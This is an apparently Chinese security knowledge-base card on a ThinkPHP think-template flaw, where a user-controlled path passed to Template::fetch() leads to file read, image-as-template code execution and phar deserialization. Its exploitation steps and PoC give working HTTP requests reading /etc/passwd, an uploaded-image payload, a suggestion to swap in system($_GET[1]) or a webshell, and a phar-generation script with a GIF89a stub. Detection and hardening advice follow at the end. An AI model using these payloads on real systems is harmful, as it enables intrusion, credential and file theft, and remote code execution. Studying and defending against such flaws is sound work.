---
id: web-php-framework-thinkphp-think-template-fetch-path-file-read-image-rce
title: think-template fetch 模板路径可控：file:// 任意文件读取、上传图片当模板编译执行，phar:// 触发反序列化
type: scenario
domain: web
path: web/php/framework
technique: think-template-fetch-controllable-path-file-read-template-include-rce
description: 应用把用户可控路径传给 think-template 的 Template::fetch() 时，parseTemplateFile 用 is_file 判定后直接 file_get_contents + 编译 + include：file:// 可读任意本地文件，上传图片中的 PHP 标签会被编译执行，phar:// 可在 PHP<8 下借 is_file 触发 phar 元数据反序列化。
tags:
- php
- thinkphp
- think-template
- file-read
- file-inclusion
- template-injection
- rce
- phar
- deserialization
- fetch
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1170
  verified_at: '2026-12-13T16:04:40+08:00'
  notes: 已对照原文全文与全部53张图片核对 fetch 路径 file 协议读取 图片当模板执行 phar 反序列化 PHP8 失效 与图一致 未在本地复现
url: /docs/web/php/framework/web-php-framework-thinkphp-think-template-fetch-path-file-read-image-rce/
draft: false
kb_aliases:
- think-template fetch 任意文件读取
- fetch 模板路径可控
- 图片当模板 RCE
- fetch phar 反序列化
- think\Template fetch
- is_file phar 触发
---

## 一句话结论

当应用把用户可控路径交给 `think\Template::fetch($path)`（think-view/think-template 组件，TP6/8）时，`parseTemplateFile()` 在 `is_file($path)` 通过后直接把该文件当模板：`file_get_contents()` 读取内容 → `compiler()` 编译写入 runtime 缓存 → `include` 执行。据此 `fetch('file:///d:/1.txt')` 可读任意本地文件，`fetch('<上传图片路径>')` 可让图片里的 `<?php ... ?>` 被编译执行（RCE）；`is_file()` 还接受 `phar://` 包装器，在 PHP<8 环境下可触发 phar 元数据反序列化，接现成 POP 链进一步 RCE。

## 原理

- **fetch 的路径处理**：`Template::fetch($template)` 先 `$template = $this->parseTemplateFile($template)`。`parseTemplateFile` 仅在路径没有扩展名（`pathinfo($template, PATHINFO_EXTENSION)` 为空）时才把 `/`、`.` 抹掉并拼上 `view_path` 与默认 `view_suffix`；像 `file:///d:/1.txt`、`phar://.../test.txt` 这类带扩展名的路径原样进入 `if (is_file($template)) { $this->includeFile[$template] = filemtime($template); return $template; }`——只判断"是不是存在的文件"，不校验目录、后缀或是否位于模板目录。
- **任意文件被当模板**：随后 `fetch` 以 md5(路径) 生成缓存名，缓存未命中时 `$content = file_get_contents($template); $this->compiler($content, $cacheFile);`，编译器把文件内容当模板源码解析（其中的 PHP 标签原样保留），写入缓存后 `storage->read()` 里 `extract($vars); include $cacheFile;`。所以任何服务器上的可读文件都会变成"模板"，其内容中的 PHP 代码随缓存 include 执行，普通文本则被原样输出（表现为任意文件读取）。
- **伪协议限制**：因为执行前有 `is_file()`，`data://`、`php://input`、`php://filter` 等不落盘包装器无法通过；`file://` 能被 `is_file`/`file_get_contents` 正常处理，因此 `fetch('file:///d:/1.txt')` 可读任意本地文件。
- **上传图片当模板**：先通过任意上传点保存含 `<?php phpinfo(); ?>`（或短标签）的图片/文本文件，再把其服务器路径交给 `fetch()`；编译器把内容写进缓存 php 文件，include 时执行其中的 PHP 代码。
- **phar 反序列化触发**：`is_file()` 支持 `phar://` 包装器，对 phar 文件做流操作时（PHP<8）会自动反序列化 phar 元数据。攻击者上传内容为"GIF89a 头 + `<?php __HALT_COMPILER(); ?>` + 恶意 metadata"的 phar（生成时需 phar.readonly=off，上传后改名为 jpg 等图片后缀），再让 `fetch('phar://<上传文件>/test.txt')` 走到 `is_file()`，即触发 metadata 反序列化；配合 ThinkPHP 自带 POP 链（如 Psr6Cache→Channel→Socket→Php::display 的 format_head 调用）得到 RCE。PHP 8 起 phar 元数据不再自动反序列化，因此该路径只在 ThinkPHP 6（PHP 7.x）等环境成立。
- **附带 sink**：`checkCache()` 会打开缓存文件读取第一行 `<?php /*serialize(includeFile)*/ ?>` 并 `unserialize()`（正则截取后判断是否为数组）；若能控制该缓存文件首行内容，也能形成反序列化入口，原文仅指出未作为主利用路径。
- **成立前提**：漏洞不在框架默认路由，而在业务把外部输入当模板路径传给 `fetch()`；runtime 模板缓存目录可写；图片模板路径需攻击者已知/可上传。

## 触发条件

- 应用存在 `$template->fetch($_GET['tpl'])` 一类把用户输入当模板文件路径的调用点（或 `View::fetch($userInput)` 且模板路径未做目录/后缀白名单）。
- 模板缓存目录对 Web 进程可写；PHP 进程可读目标文件（file 读取）或有可访问的上传目录（图片模板）。
- phar 变体：目标 PHP < 8（如 ThinkPHP 6 + PHP 7.x），存在可用的反序列化 POP 链类，且上传点允许保存 phar 内容（GIF89a stub 可绕过图片后缀/内容检查）。
- 攻击者能将 `file://`、`phar://` 或上传文件路径传入该参数，输入未被 schema/目录白名单限制。

## 利用步骤

1. 探测参数是否进入 `fetch`：传入一个不存在的路径观察异常/报错（`template not exists`），再传入一个已知存在的文件路径（如 `file:///etc/hostname`）观察内容是否输出。
2. 任意文件读取：`fetch('file:///etc/passwd')`（Windows：`fetch('file:///d:/1.txt')`）；`data://`、`php://filter` 等会被 `is_file` 挡掉。
3. 图片模板 RCE：上传内容含 `<?php phpinfo(); ?>` 的图片（可用 GIF89a 头 + PHP 代码），取得服务器路径后 `fetch('<路径>')`，页面执行 phpinfo 即成功；换成 `system($_GET[1])` 或写 webshell。
4. phar 反序列化（PHP<8）：本地用 `new Phar('phar.phar')` 生成 stub 为 `GIF89a<?php __HALT_COMPILER(); ?>`、metadata 为 POP 链对象的 phar，改名为 `phar.jpg` 上传；请求 `fetch('phar://<上传绝对路径>/test.txt')` 触发 `is_file()` 反序列化。
5. 结合现成 POP 链（如 Psr6Cache/Channel/Socket/Php::display）执行任意代码；成功后清理上传文件。

## PoC

```php
// 存在漏洞的控制器写法（示意）
public function render($tpl = '') {
    $template = new \think\Template();
    $template->fetch($tpl);      // 用户可控路径
}
```

```http
GET /index.php/render?tpl=file:///etc/passwd HTTP/1.1
GET /index.php/render?tpl=file:///d:/1.txt HTTP/1.1
GET /index.php/render?tpl=D:/webroot/public/upload/111.jpg HTTP/1.1   # 图片内容含 <?php phpinfo(); ?>
GET /index.php/render?tpl=phar://D:/webroot/public/upload/phar.jpg/test.txt HTTP/1.1  # PHP<8
```

```php
// phar 生成（攻击者本地，phar.readonly=off）
$phar = new Phar('phar.phar');
$phar->startBuffering();
$phar->setStub("GIF89a" . "<?php __HALT_COMPILER(); ?>");
$phar->setMetadata($popChainObject);            // 现成 ThinkPHP POP 链对象
$phar->addFromString("test.txt", "33333");
$phar->stopBuffering();
// 上传 phar.phar（改名 phar.jpg），再让 fetch 以 phar://.../test.txt 访问
```

## 变体与关联

- **phar POP 链**：文中使用的 gadget 与 [[web-php-deserialization-thinkphp6-psr6cache-channel-socket-invoke-display-eval]] 相同（Psr6Cache→Channel→Socket→Php::display eval）；本条只提供 `think-template fetch` 的 `is_file(phar://)` 触发入口。
- **内容变体**：若可控的是 `fetch()/display()` 的模板内容而非路径，标签语法本身即可 RCE，见本目录模板内容注入卡。
- **同族入口**：ThinkPHP 3.2 的 `View::fetch → parseTemplate is_file 直返` + 上传图片模板，见 [[web-php-framework-thinkphp32-parse-template-isfile-uploaded-image-rce]]；TP5 `view($userInput)` 模板路径可控见 [[web-php-file-inclusion-thinkphp-view-template]]。
- **边界**：模板路径被限制在白名单目录/后缀内、`parseTemplateFile` 校验扩展名、缓存目录不可写、上传内容被完全重编码破坏、或目标为 PHP 8（phar metadata 不反序列化）时失效。
- **修复注意**：仅把 `fetch` 参数当相对模板名拼接（加 `view_path` 前缀）并不足够，若 `is_file` 判断在拼接前/后仍接受绝对路径与 `file://`、`phar://`，文件读取/模板执行/phar 触发仍然成立；必须做目录+后缀白名单并禁用包装器。

## 检测与防御

- **代码层**：禁止把用户输入作为 `fetch()/display()` 的模板路径；模板名使用固定枚举或白名单；不要在模板路径参数上允许 `:`、`../`、`://`。
- **配置层**：runtime 模板缓存目录移出 Web 根且限制写权限；上传目录与模板目录隔离；PHP 升级到 8+ 可消除 phar metadata 自动反序列化，但不能消除文件读取与图片模板执行。
- **检测**：请求参数中出现 `file://`、`phar://`、`php://`、`data://`、`../` 或指向 upload 目录的图片路径；模板缓存目录新增含图片头（GIF89a/PNG）或 PHP 标签的 php 缓存文件；上传文件被 `is_file`/`filemtime` 后紧接着出现 include 行为。
- **响应**：隔离并清理缓存/上传目录，修复模板路径入口，审计全部 `fetch/display` 调用点，轮换凭据。
